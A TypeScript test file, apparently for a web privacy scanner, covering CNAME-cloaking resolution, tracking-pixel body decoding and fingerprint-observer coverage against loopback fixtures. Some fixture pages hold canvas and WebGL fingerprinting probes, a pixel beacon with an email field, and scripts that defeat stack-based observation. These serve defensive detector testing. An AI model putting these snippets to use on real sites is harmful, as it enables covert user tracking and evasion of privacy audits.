    assert.deepEqual([...resolvedHosts].sort(), ["assets.cname-split.com", "metrics.cname-split.com"]);
    assert.deepEqual((result.cnameCloaks ?? []).map((cloak) => cloak.host), ["metrics.cname-split.com"]);
    assert.deepEqual(
      measurement.evidence.cnameCloaks.map((cloak) => [cloak.host, cloak.cname]),
      [["metrics.cname-split.com", "cname-split.sc.omtrdc.net"]]
    );
    assert.deepEqual(measurement.measurement.detectors["cname-uncloaking"], {
      version: DETECTOR_VERSIONS["cname-uncloaking"],
      status: "partial",
      reason: "scan-failed",
      phaseId: 0
    });
    assert.deepEqual(
      measurement.measurement.qualityFacts.captureLoss.filter((loss) => loss.detail === "cname-lookups"),
      [{ family: "detector-output", phaseId: 0, kind: "dropped", count: 1, detail: "cname-lookups" }]
    );
    // No candidate was left past the bound, so no omitted line; the failed
    // lookup has its own (finding P17), and v1 withholds the CNAME cloaking
    // claim beside the cloak it still publishes, as r2 does.
    assert.equal(result.warnings.includes(CNAME_CANDIDATES_OMITTED_WARNING), false);
    assert.equal(result.warnings.includes(CNAME_LOOKUP_FAILED_WARNING), true);
    const { r2, v1, v1Report } = bothWireDisplayFacts(visit);
    assert.equal(v1Report.warnings.includes(CNAME_LOOKUP_FAILED_WARNING), true, "the sanitizer admits the line");
    assert.deepEqual((v1Report.cnameCloaks ?? []).map((cloak) => cloak.host), ["metrics.cname-split.com"]);
    assert.equal(r2.claims["cname-cloaking"].allowed, false);
    assert.equal(v1.claims["cname-cloaking"].allowed, false);
    assertV1WithholdsEachClaimR2Withholds(r2, v1);
    // The visit publishes, with the cloak on the public r2 wire.
    const report = toPublicScanReportR2(
      buildRuntimeScanReportV2R2(visit, "public-api", {
        SITE_BEHAVIOR_LAB_BUILD_COMMIT: "a".repeat(40)
      } as NodeJS.ProcessEnv)
    );
    assert.deepEqual(report.run.evidence.cnameCloaks.map((cloak) => cloak.host), ["metrics.cname-split.com"]);
    assert.equal(report.run.detectors["cname-uncloaking"].status, "partial");
  } finally {
    if (previousConsentVerification === undefined) delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    else process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = previousConsentVerification;
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

/**
 * Answer node:dns's resolveCname from `aliases`, each name's one CNAME, with
 * ENODATA for every other name, while `run` runs, recording each name looked
 * up. The scanner's own resolver then runs and no lookup leaves this machine.
 */
async function withCnameAliases<T>(
  aliases: Readonly<Record<string, string>>,
  run: (lookups: string[]) => Promise<T>
): Promise<T> {
  const resolver = dnsPromises as unknown as { resolveCname: (name: string) => Promise<string[]> };
  const original = resolver.resolveCname;
  const lookups: string[] = [];
  resolver.resolveCname = async (name: string) => {
    lookups.push(name);
    const next = aliases[name.toLowerCase()];
    if (next) return [next];
    throw Object.assign(new Error(`queryCname ENODATA ${name}`), { code: "ENODATA" });
  };
  try {
    return await run(lookups);
  } finally {
    resolver.resolveCname = original;
  }
}

/** Aliases that chain `host` through `names` in order, the last with no CNAME. */
function cnameAliasChain(host: string, names: readonly string[]): Record<string, string> {
  const aliases: Record<string, string> = {};
  let current = host;
  for (const name of names) {
    aliases[current] = name;
    current = name;
  }
  return aliases;
}

/**
 * Scan a page that loads one first-party subdomain, metrics.<site>, through
 * the scanner's own CNAME resolver, with resolveCname answering from
 * `aliases` (withCnameAliases).
 */
async function scanCnameChain(site: string, aliases: Readonly<Record<string, string>>) {
  const upstream = createServer((request, response) => {
    const host = request.headers.host?.split(":")[0] ?? "";
    if (host === site) {
      response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
      response.end(`<!doctype html><title>CNAME chain fixture</title><script src="http://metrics.${site}/m.js"></script>`);
      return;
    }
    response.writeHead(200, { "content-type": "application/javascript" });
    response.end("globalThis.loaded = true;");
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");
  const previousConsentVerification = process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
  process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = "1";
  try {
    return await withCnameAliases(aliases, async (lookups) => {
      const visit = await scanSiteWithMeasurement(
        { url: `http://${site}/`, device: "desktop", gpcEnabled: false, consentMode: "observe" },
        {
          publicUrlAlreadyVerified: true,
          verifyPublicUrl: async () => undefined,
          resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
          connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1")
        }
      );
      return {
        visit,
        lookups: [...lookups],
        detector: visit.measurement.measurement.detectors["cname-uncloaking"],
        losses: visit.measurement.measurement.qualityFacts.captureLoss.filter((loss) => loss.detail === "cname-lookups"),
        cloaks: visit.measurement.evidence.cnameCloaks.map((cloak) => [cloak.host, cloak.cname, cloak.tracker.entity]),
        failedLookupLine: visit.result.warnings.includes(CNAME_LOOKUP_FAILED_WARNING)
      };
    });
  } finally {
    if (previousConsentVerification === undefined) delete process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION;
    else process.env.SITE_BEHAVIOR_LAB_CONSENT_VERIFICATION = previousConsentVerification;
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
}

const CNAME_LOOKUP_FAILED_LOSS = { family: "detector-output", phaseId: 0, kind: "dropped", count: 1, detail: "cname-lookups" };

test("a CNAME chain whose tracker sits four names down yields the cloak", { timeout: 30_000 }, async () => {
  // dns-cname-chain@5 stopped after three names and reported them as the
  // whole chain, complete with no cloak.
  const names = ["edge.alias-one.net", "edge.alias-two.net", "edge.alias-three.net", "cname-depth.sc.omtrdc.net"];
  const scanned = await scanCnameChain("cname-depth.com", cnameAliasChain("metrics.cname-depth.com", names));
  assert.deepEqual(scanned.cloaks, [["metrics.cname-depth.com", "cname-depth.sc.omtrdc.net", "Adobe"]]);
  assert.deepEqual((scanned.visit.result.cnameCloaks ?? []).map((cloak) => cloak.tracker.entity), ["Adobe"]);
  assert.deepEqual(scanned.detector, { version: DETECTOR_VERSIONS["cname-uncloaking"], status: "complete", phaseId: 0 });
  assert.deepEqual(scanned.losses, []);
  assert.equal(scanned.failedLookupLine, false);
  assert.deepEqual(scanned.lookups, ["metrics.cname-depth.com", ...names]);
});

test("a CNAME chain past the hop bound records the failed-lookup loss, never a complete negative", { timeout: 30_000 }, async () => {
  // Eleven aliases and no tracker in the ten the resolver follows: the name
  // past them may be the tracker, so the lookup did not complete.
  const names = Array.from({ length: 11 }, (_, index) => `hop${index + 1}.alias-host.net`);
  const scanned = await scanCnameChain("cname-long.com", cnameAliasChain("metrics.cname-long.com", names));
  assert.deepEqual(scanned.detector, {
    version: DETECTOR_VERSIONS["cname-uncloaking"], status: "failed", reason: "scan-failed", phaseId: 0
  });
  assert.deepEqual(scanned.losses, [CNAME_LOOKUP_FAILED_LOSS]);
  assert.equal(scanned.failedLookupLine, true);
  assert.deepEqual(scanned.cloaks, []);
  const { r2, v1, v1Report } = bothWireDisplayFacts(scanned.visit);
  assert.equal(v1Report.warnings.includes(CNAME_LOOKUP_FAILED_WARNING), true, "the sanitizer admits the line");
  assert.equal(r2.claims["cname-cloaking"].allowed, false);
  assert.equal(v1.claims["cname-cloaking"].allowed, false);
  assertV1WithholdsEachClaimR2Withholds(r2, v1);
  assert.equal(scanned.lookups.length, CNAME_MAX_HOPS);
  assert.deepEqual(scanned.lookups, ["metrics.cname-long.com", ...names.slice(0, CNAME_MAX_HOPS - 1)]);
});

test("a three-CNAME chain that ends in ENODATA stays complete", { timeout: 30_000 }, async () => {
  // The resolver asks the third alias for its CNAME and hears that it has
  // none, so the chain ended inside the bound.
  const names = ["hop1.alias-host.net", "hop2.alias-host.net", "hop3.alias-host.net"];
  const scanned = await scanCnameChain("cname-short.com", cnameAliasChain("metrics.cname-short.com", names));
  assert.deepEqual(scanned.detector, { version: DETECTOR_VERSIONS["cname-uncloaking"], status: "complete", phaseId: 0 });
  assert.deepEqual(scanned.losses, []);
  assert.equal(scanned.failedLookupLine, false);
  assert.deepEqual(scanned.cloaks, []);
  assert.deepEqual(scanned.lookups, ["metrics.cname-short.com", ...names]);
});

test("a CNAME loop records the failed-lookup loss, never a complete negative", { timeout: 30_000 }, async () => {
  // A chain that comes back to a name it passed never reaches one without a
  // CNAME. dns-cname-chain@5 walked it three times round and reported it
  // complete.
  const scanned = await scanCnameChain("cname-loop.com", {
    "metrics.cname-loop.com": "loop-a.alias-host.net",
    "loop-a.alias-host.net": "loop-b.alias-host.net",
    "loop-b.alias-host.net": "loop-a.alias-host.net"
  });
  assert.deepEqual(scanned.detector, {
    version: DETECTOR_VERSIONS["cname-uncloaking"], status: "failed", reason: "scan-failed", phaseId: 0
  });
  assert.deepEqual(scanned.losses, [CNAME_LOOKUP_FAILED_LOSS]);
  assert.equal(scanned.failedLookupLine, true);
  assert.deepEqual(scanned.cloaks, []);
  assert.deepEqual(scanned.lookups, ["metrics.cname-loop.com", "loop-a.alias-host.net", "loop-b.alias-host.net"]);
});

test("a tracker within the hop bound stands as a cloak though the chain goes on past it", { timeout: 30_000 }, async () => {
  // The tracker is five names down, past dns-cname-chain@5's bound, and the
  // chain continues past the ten names the resolver follows. What lies beyond
  // cannot undo the alias it reached, so no loss is recorded.
  const names = [
    "edge.alias-one.net", "edge.alias-two.net", "edge.alias-three.net", "edge.alias-four.net",
    "cname-past.sc.omtrdc.net",
    ...Array.from({ length: 7 }, (_, index) => `hop${index + 1}.alias-host.net`)
  ];
  const scanned = await scanCnameChain("cname-past.com", cnameAliasChain("metrics.cname-past.com", names));
  assert.deepEqual(scanned.cloaks, [["metrics.cname-past.com", "cname-past.sc.omtrdc.net", "Adobe"]]);
  assert.deepEqual(scanned.detector, { version: DETECTOR_VERSIONS["cname-uncloaking"], status: "complete", phaseId: 0 });
  assert.deepEqual(scanned.losses, []);
  assert.equal(scanned.failedLookupLine, false);
  assert.equal(scanned.lookups.length, CNAME_MAX_HOPS, "the chain is unfinished at the bound");
});

test("a CNAME chain the scan deadline cuts is a failed lookup, never an unfinished or a complete chain", async () => {
  // The first lookup answers at once with a tracker; the next one's answer is
  // held 5 s, past a deadline 1 s away, so its own timeout, clamped to the
  // time left, cuts it. A chain cut there must reject, as a lookup that fails
  // does, so the caller records the failed-lookup loss; returned as
  // unfinished, its tracker would stand with no loss, and returned as a
  // chain, it would read as complete.
  const resolver = dnsPromises as unknown as { resolveCname: (name: string) => Promise<string[]> };
  const original = resolver.resolveCname;
  const lookups: string[] = [];
  resolver.resolveCname = (name: string) => {
    lookups.push(name);
    if (name === "metrics.cname-cut.com") return Promise.resolve(["cname-cut.sc.omtrdc.net"]);
    return new Promise<string[]>((resolve) => {
      setTimeout(() => resolve(["hop1.alias-host.net"]), 5_000).unref();
    });
  };
  try {
    await assert.rejects(resolveCnameChainViaDns("metrics.cname-cut.com", Date.now() + 1_000), /dns-lookup-timeout/);
    assert.deepEqual(lookups, ["metrics.cname-cut.com", "cname-cut.sc.omtrdc.net"]);
    // A lookup the deadline has already passed is never started.
    lookups.length = 0;
    await assert.rejects(resolveCnameChainViaDns("metrics.cname-cut.com", Date.now() - 1), /cname-deadline-exceeded/);
    assert.deepEqual(lookups, []);
  } finally {
    resolver.resolveCname = original;
  }
});

test("the scanner's CNAME hop bound is the reviewer reference's", async () => {
  // scripts/calibration-cname-reference-lib.mjs takes nothing from the
  // scanner, so the two cannot share a constant. Drive both resolvers over the
  // same endless chain and require the same bound and the same verdict.
  const reference = (await nativeImport(
    pathToFileURL(path.join(process.cwd(), "scripts", "calibration-cname-reference-lib.mjs")).href
  )) as {
    resolveCnameChain: (host: string, options: { resolverAddress: string }) => Promise<{
      chain: string[];
      terminated: boolean;
      failureCode: string | null;
    }>;
  };
  const endless = (name: string): string => {
    const match = /^hop(\d+)\.pin-chain\.net$/.exec(name);
    return `hop${match ? Number(match[1]) + 1 : 1}.pin-chain.net`;
  };
  const prototype = dnsPromises.Resolver.prototype as unknown as { resolveCname: (name: string) => Promise<string[]> };
  const scanner = dnsPromises as unknown as { resolveCname: (name: string) => Promise<string[]> };
  const originalPrototype = prototype.resolveCname;
  const originalScanner = scanner.resolveCname;
  let referenceLookups = 0;
  let scannerLookups = 0;
  prototype.resolveCname = async (name: string) => {
    referenceLookups += 1;
    return [endless(name)];
  };
  scanner.resolveCname = async (name: string) => {
    scannerLookups += 1;
    return [endless(name)];
  };
  try {
    const referenceChain = await reference.resolveCnameChain("metrics.pin-chain.com", { resolverAddress: "127.0.0.1" });
    const scannerChain = await resolveCnameChainViaDns("metrics.pin-chain.com", Date.now() + 30_000);
    assert.equal(CNAME_MAX_HOPS, 10);
    assert.equal(referenceLookups, CNAME_MAX_HOPS);
    assert.equal(scannerLookups, CNAME_MAX_HOPS);
    assert.deepEqual(scannerChain, { chain: referenceChain.chain, terminated: false });
    assert.equal(referenceChain.terminated, false);
    assert.equal(referenceChain.failureCode, "MAX_HOPS");
  } finally {
    prototype.resolveCname = originalPrototype;
    scanner.resolveCname = originalScanner;
  }
});

const pixelBodyCases: Array<{
  name: string;
  expression: string;
  reason: string;
  kind: string;
  url?: string;
  contentType?: string;
}> = [
  { name: "truncated", expression: `"x".repeat(${MAX_CAPTURED_BODY_CHARS + 1})`, reason: "evidence-cap-reached", kind: "truncated" },
  { name: "malformed JSON", expression: JSON.stringify('{"event":'), reason: "scan-failed", kind: "dropped" },
  { name: "unsupported JSON", expression: JSON.stringify('{"unknown":{"email":"populated"}}'), reason: "scan-failed", kind: "dropped" },
  {
    // A multipart body with no close delimiter: the part it cut off is not
    // evidence of absence, so the Meta row must not read as fully decoded.
    name: "malformed multipart",
    url: "http://www.facebook.com/tr/",
    contentType: "multipart/form-data; boundary=fixture",
    expression: JSON.stringify('--fixture\r\nContent-Disposition: form-data; name="ev"\r\n\r\nPurchase\r\n--fixture\r\nContent-Disposition: form-data; name="ud[em]"\r\n\r\npopulated'),
    reason: "scan-failed",
    kind: "dropped"
  },
  {
    // Well framed by its own first line, but not by the boundary the request
    // declared. The declared Content-Type reaches the decoder from capture, so
    // the body is not read by sniffing alone.
    name: "mismatched multipart boundary",
    url: "http://www.facebook.com/tr/",
    contentType: "multipart/form-data; boundary=declared",
    expression: JSON.stringify('--fixture\r\nContent-Disposition: form-data; name="ev"\r\n\r\nPurchase\r\n--fixture--\r\n'),
    reason: "scan-failed",
    kind: "dropped"
  }
];
for (const pixelBodyCase of pixelBodyCases) {
  test(`a ${pixelBodyCase.name} recognized pixel POST censors pixel detector output`, { timeout: 30_000 }, async () => {
    const upstream = createServer((request, response) => {
      const host = request.headers.host?.split(":")[0] ?? "";
      if (host === "pixel-body.test") {
        response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
        response.end(`<!doctype html><title>Pixel body fixture</title><script>
          fetch(${JSON.stringify(pixelBodyCase.url ?? "http://analytics.tiktok.com/api/v2/pixel")}, {
            method: "POST",
            mode: "no-cors",
            ${pixelBodyCase.contentType ? `headers: { "content-type": ${JSON.stringify(pixelBodyCase.contentType)} },` : ""}
            body: ${pixelBodyCase.expression}
          }).catch(() => undefined);
        </script>`);
        return;
      }
      response.writeHead(204);
      response.end();
    });
    await new Promise<void>((resolve, reject) => {
      upstream.once("error", reject);
      upstream.listen(0, "127.0.0.1", resolve);
    });
    const address = upstream.address();
    assert.ok(address && typeof address === "object");

    try {
      const { result, measurement } = await scanSiteWithMeasurement(
        {
          url: "http://pixel-body.test/",
          device: "desktop",
          gpcEnabled: false,
          consentMode: "observe"
        },
        {
          publicUrlAlreadyVerified: true,
          verifyPublicUrl: async () => undefined,
          resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
          connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
          resolveCnameChain: async () => []
        }
      );

      assert.equal(result.warnings.includes(PIXEL_DECODE_CAPTURE_LOSS_WARNING), true);
      assert.deepEqual(measurement.measurement.detectors["pixel-events"], {
        version: "pixel-request-decoder@7",
        status: "partial",
        reason: pixelBodyCase.reason,
        phaseId: 0
      });
      assert.ok(
        measurement.measurement.qualityFacts.captureLoss.some(
          (loss) =>
            loss.family === "detector-output" &&
            loss.kind === pixelBodyCase.kind &&
            loss.detail === "pixel-decode"
        )
      );
    } finally {
      await closeSharedBrowserForTests();
      await new Promise<void>((resolve) => upstream.close(() => resolve()));
    }
  });

}

test("a Meta Pixel sendBeacon(FormData) request decodes its multipart fields", { timeout: 30_000 }, async () => {
  // fbevents.js flushes through navigator.sendBeacon(url, FormData), which
  // Chromium serializes as multipart/form-data. The body used to pass the
  // urlencoded sniff (it contains "=" in every name="..."), decode to nothing,
  // and publish a complete Meta row with no event and no identifier field.
  const upstream = createServer((request, response) => {
    const host = request.headers.host?.split(":")[0] ?? "";
    if (host === "pixel-beacon.test") {
      response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
      response.end(`<!doctype html><title>Pixel beacon fixture</title><script>
        const form = new FormData();
        form.append("id", "1234567890");
        form.append("ev", "Purchase");
        form.append("ud[em]", "${"a".repeat(64)}");
        form.append("ud[ph]", "");
        navigator.sendBeacon("http://www.facebook.com/tr/", form);
      </script>`);
      return;
    }
    response.writeHead(204);
    response.end();
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  try {
    const { result, measurement } = await scanSiteWithMeasurement(
      {
        url: "http://pixel-beacon.test/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "observe"
      },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => []
      }
    );

    assert.ok(
      result.requests.some(
        (request) => request.domain === "www.facebook.com" && request.method === "POST" && request.resourceType === "ping"
      ),
      "the beacon reached request capture"
    );
    assert.deepEqual(result.pixelEvents, [
      { platform: "Meta", product: "Meta Pixel", events: ["Purchase"], advancedMatching: ["email"], requests: 1 }
    ]);
    assert.equal(result.warnings.includes(PIXEL_DECODE_CAPTURE_LOSS_WARNING), false);
    assert.equal(measurement.measurement.detectors["pixel-events"].status, "complete");
    assert.equal(
      measurement.measurement.qualityFacts.captureLoss.some((loss) => loss.detail === "pixel-decode"),
      false
    );
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

// A stack the observer cannot trust is an integrity exit, which still nulls
// the frame: the page locks Error.prepareStackTrace, then registers input
// listeners from a task, where no current script names the registrant. Since
// fingerprint-observer@7 a canvas flood no longer does; it withholds only the
// canvas summary.
const STACK_LOCKED_LISTENER_SCRIPT =
  '<script>try { Object.defineProperty(Error, "prepareStackTrace", { configurable: false, writable: false, value: () => "" }); } catch (error) {}' +
  ' setTimeout(() => { for (const type of ["keydown", "input", "mousemove", "click"]) document.addEventListener(type, () => undefined); }, 0);</script>';

test("scanSite marks fingerprint coverage partial when a poisoned main frame is masked by a readable iframe", { timeout: 20_000 }, async () => {
  const upstream = createServer((request, response) => {
    const host = request.headers.host?.split(":")[0];
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    if (host === "clean-fingerprint-frame.test") {
      response.end("<!doctype html><title>clean child</title>");
      return;
    }
    response.end(`<!doctype html><title>partial fingerprint coverage</title>
      <iframe src="http://clean-fingerprint-frame.test/frame"></iframe>
      ${STACK_LOCKED_LISTENER_SCRIPT}`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  try {
    const { result, measurement: staged } = await scanSiteWithMeasurement(
      {
        url: "http://fingerprint-partial.test/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "observe"
      },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => []
      }
    );
    assert.deepEqual(staged!.measurement.detectors["fingerprint-heuristics"], {
      version: "fingerprint-observer@16",
      status: "partial",
      reason: "scan-failed",
      phaseId: 0
    });
    // v1 has no quality block, so this warning is the ONLY channel that records
    // the loss on that wire. Without it the reader cannot tell a dead observer
    // from a clean observation of nothing, and publishes an unhedged absence.
    assert.equal(
      result.warnings.includes(FINGERPRINT_OBSERVER_CAPTURE_LOSS_WARNING),
      true,
      "incomplete fingerprint frame coverage must be disclosed on the v1 wire"
    );
    assert.equal(
      staged!.measurement.qualityFacts.captureLoss.some(
        (loss) =>
          loss.family === "fingerprinting" &&
          loss.phaseId === 0 &&
          loss.kind === "dropped" &&
          loss.count >= 1
      ),
      true
    );
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

// A readable document at the end of a phase cannot account for a frame
// that left during it. Exercise each side separately and together. A
// reload after a bounded passive read creates a second, independent gap.
for (const { name, passive, click, expected } of [
  { name: "no document loss", passive: "keep", click: "stay", expected: [] },
  { name: "passive frame removed", passive: "remove", click: "stay", expected: ["passive"] },
  { name: "consent frame removed", passive: "keep", click: "remove", expected: ["consent"] },
  { name: "both frames removed", passive: "remove", click: "remove", expected: ["passive", "consent"] },
  { name: "passive canvas limit then reload", passive: "bounded", click: "reload", expected: ["passive", "consent"] }
] as const) {
  test(`fingerprint observer loss stays with its phase: ${name}`, { timeout: 30_000 }, async () => {
    const action = click === "reload" ? "location.reload();"
      : click === "remove" ? "document.getElementById('second').remove();" : "";
    const upstream = createServer((request, response) => {
      const host = request.headers.host?.split(":")[0] ?? "";
      response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
      if (host === "clean-fingerprint-phase.test") {
        response.end("<!doctype html><title>clean fingerprint frame</title>");
        return;
      }
      const consented = (request.headers.cookie ?? "").includes(
        "cmp-choice=granted"
      );
      response.end(
        consented
          ? "<!doctype html><title>clean post-consent snapshot</title><p>Thanks</p>"
          : `<!doctype html><title>passive fingerprint loss</title>
            <div id="onetrust-banner-sdk">
              <button id="onetrust-accept-btn-handler"
                onclick="document.cookie='cmp-choice=granted; path=/'; this.parentNode.remove(); ${action}">
                Accept all
              </button>
            </div>
            ${passive === "remove" ? '<iframe src="http://clean-fingerprint-phase.test/first" onload="this.remove()"></iframe>' : ""}
            <iframe id="second" src="http://clean-fingerprint-phase.test/frame"></iframe>
            <script>
              if (${passive === "bounded"}) {
                for (let index = 0; index <= 256; index += 1) {
                  const canvas = document.createElement("canvas");
                  canvas.getContext("2d").fillText("abcdefghij", 0, 16);
                }
              }
            </script>`
      );
    });
    await new Promise<void>((resolve, reject) => {
      upstream.once("error", reject);
      upstream.listen(0, "127.0.0.1", resolve);
    });
    const address = upstream.address();
    assert.ok(address && typeof address === "object");

    try {
      const { result, measurement: staged } = await scanSiteWithMeasurement(
        {
          url: "http://fingerprint-phase.test/",
          device: "desktop",
          gpcEnabled: false,
          consentMode: "accept-all"
        },
        {
          publicUrlAlreadyVerified: true,
          verifyPublicUrl: async () => undefined,
          resolvePublicHost: async () => [
            { address: "93.184.216.34", family: 4 }
          ],
          connectProxyUpstreamForTests: () =>
            connect(address.port, "127.0.0.1"),
          resolveCnameChain: async () => []
        }
      );

      const consentPhase = staged.measurement.phases.find(
        (phase) => phase.kind === "consent-interaction"
      );
      assert.ok(consentPhase);
      assert.equal(staged.consent?.controlActivated, true);
      assert.equal(result.warnings.includes(FINGERPRINT_OBSERVER_CAPTURE_LOSS_WARNING), expected.length > 0);
      const losses = staged.measurement.qualityFacts.captureLoss
        .filter(loss => loss.family === "fingerprinting" && loss.detail === "fingerprint-observer")
        .map(({ phaseId, kind, count }) => ({ phaseId, kind, count }));
      assert.deepEqual(losses, expected.map(phase => ({
        phaseId: phase === "passive" ? 0 : consentPhase.phaseId, kind: "dropped", count: 1
      })));
      assert.deepEqual(staged.measurement.detectors["fingerprint-heuristics"], {
        version: "fingerprint-observer@16",
        ...(expected.length ? { status: "partial", reason: "scan-failed" } : { status: "complete" }),
        phaseId: consentPhase.phaseId
      });
    } finally {
      await closeSharedBrowserForTests();
      await new Promise<void>((resolve) => upstream.close(() => resolve()));
    }
  });
}

test("a fingerprint observer that read no frame at all records the same capture loss", { timeout: 20_000 }, async () => {
  // "failed" coverage (readableFrames === 0) is the strongest reason to hedge,
  // but the r2 producer only recorded a loss for "partial", so a page that
  // defeated the observer outright emitted quality.byFamily.fingerprinting
  // "complete" and the report published an unhedged "No fingerprint-like API
  // calls observed". The v1 warning covered both states all along.
  const upstream = createServer((_request, response) => {
    response.writeHead(200, { "content-type": "text/html; charset=utf-8" });
    // Same locked stack the partial-coverage test uses, but with no readable
    // iframe beside it: the observer loses coverage in the only frame there is,
    // so readableFrames is 0 and the status is "failed" rather than "partial".
    response.end(`<!doctype html><title>no readable fingerprint frame</title>
      ${STACK_LOCKED_LISTENER_SCRIPT}`);
  });
  await new Promise<void>((resolve, reject) => {
    upstream.once("error", reject);
    upstream.listen(0, "127.0.0.1", resolve);
  });
  const address = upstream.address();
  assert.ok(address && typeof address === "object");

  try {
    const { result, measurement: staged } = await scanSiteWithMeasurement(
      {
        url: "http://fingerprint-failed.test/",
        device: "desktop",
        gpcEnabled: false,
        consentMode: "observe"
      },
      {
        publicUrlAlreadyVerified: true,
        verifyPublicUrl: async () => undefined,
        resolvePublicHost: async () => [{ address: "93.184.216.34", family: 4 }],
        connectProxyUpstreamForTests: () => connect(address.port, "127.0.0.1"),
        resolveCnameChain: async () => []
      }
    );
    assert.equal(
      result.warnings.includes(FINGERPRINT_OBSERVER_CAPTURE_LOSS_WARNING),
      true,
      "a dead observer must be disclosed on the v1 wire"
    );
    // The r2 facts must agree with that warning, because familyCensoredOnRun
    // consults byFamily first on recorded quality and never reads warning text.
    assert.equal(
      staged!.measurement.qualityFacts.captureLoss.some(
        (loss) =>
          loss.family === "fingerprinting" &&
          loss.kind === "dropped" &&
          loss.detail === "fingerprint-observer" &&
          loss.count >= 1
      ),
      true,
      "a dead observer must also be a recorded fingerprinting capture loss"
    );
  } finally {
    await closeSharedBrowserForTests();
    await new Promise<void>((resolve) => upstream.close(() => resolve()));
  }
});

// A first-party wrapper that pads every addEventListener call past both of the
// observer's stack captures (64 frames, then 512 for a capture that saturated
// with no third-party frame), the shape Zone.js and deep React render chains
// produce on real sites, made deeper than any the October news sweep showed.
const SATURATING_WRAPPER_SCRIPT =
  "const observerAdd = EventTarget.prototype.addEventListener;" +
  "function pad(target, args, depth) {" +
  "  if (depth > 0) return pad(target, args, depth - 1);" +
  "  return observerAdd.apply(target, args);" +
  "}" +
  "EventTarget.prototype.addEventListener = function deepAdd(...args) { return pad(this, args, 600); };";

// A deferred third-party task: canvas text readback, the unmasked WebGL
// renderer read plus a pixel read, then input listeners registered through
// whatever addEventListener the page installed.
const PROBE_THEN_REGISTER_SCRIPT =
  "window.probeThenRegister = function probeThenRegister() {" +
  '  const canvas = document.querySelector("#c");' +
  '  canvas.getContext("2d").fillText("abcdefghijklmnop", 0, 16);' +
  "  canvas.toDataURL();" +
  '  const gl = document.querySelector("#g").getContext("webgl");' +
  "  gl.getExtension('WEBGL_debug_renderer_info'); gl.getParameter(37446);" +
  "  gl.readPixels(0, 0, 16, 16, gl.RGBA, gl.UNSIGNED_BYTE, new Uint8Array(1024));" +
  '  const field = document.querySelector("#field");' +
  '  ["input","keydown","change","paste"].forEach(type => field.addEventListener(type, () => undefined));' +
  "};";

test("fingerprintObserverLossRealms counts unreadable frames, summary-withheld frames and unread worker realms once each", () => {
  // summaryWithheldFrames already counts a frame with two causes (bounded
  // listener attribution and an overflowed canvas bound) once; the collector
  // test holds that.
  const realms = (
    attemptedFrames: number,
    readableFrames: number,
    summaryWithheldFrames: number,
    attemptedWorkerRealms = 0,
    readableWorkerRealms = 0
  ) => ({ attemptedFrames, readableFrames, summaryWithheldFrames, attemptedWorkerRealms, readableWorkerRealms });
  assert.equal(fingerprintObserverLossRealms(realms(3, 3, 0)), 0);
  assert.equal(fingerprintObserverLossRealms(realms(3, 2, 0)), 1);
  assert.equal(fingerprintObserverLossRealms(realms(3, 3, 2)), 2);
  assert.equal(fingerprintObserverLossRealms(realms(3, 2, 1)), 2);
  // A worker is not a frame: it adds to the loss and never to frame coverage.
  assert.equal(fingerprintObserverLossRealms(realms(3, 3, 0, 4, 1)), 3);
  assert.equal(fingerprintObserverLossRealms(realms(3, 2, 1, 2, 1)), 3);
  assert.equal(fingerprintFrameCoverageStatus(realms(3, 3, 0, 4, 1)), "complete");
  assert.equal(fingerprintWorkerRealmLoss(realms(3, 3, 0, 4, 1)), 3);
  assert.equal(fingerprintWorkerRealmLoss(realms(3, 2, 0, 2, 2)), 0);
});

test("a saturated listener stack publishes the frame's canvas and WebGL evidence as a censored family", { timeout: 30_000 }, async () => {
  // The citi.com and capitalone.com shape on the loopback. The observer used
  // to null this whole frame, so the report published no fingerprint events
  // and no detections for a visit that read canvas text back and read the
  // unmasked WebGL renderer. Only the listener attribution is unknown; that
  // is what must stay censored, as capture loss with a partial detector.
  const upstream = createServer((request, response) => {
    const host = request.headers.host?.split(":")[0] ?? "";
    if (host === "recorder.example.net") {
      response.writeHead(200, { "content-type": "text/javascript" });
      response.end(PROBE_THEN_REGISTER_SCRIPT);
      return;
    }
    if (request.url === "/wrapper.js") {
      response.writeHead(200, { "content-type": "text/javascript" });
      response.end(SATURATING_WRAPPER_SCRIPT);
      return;
    }
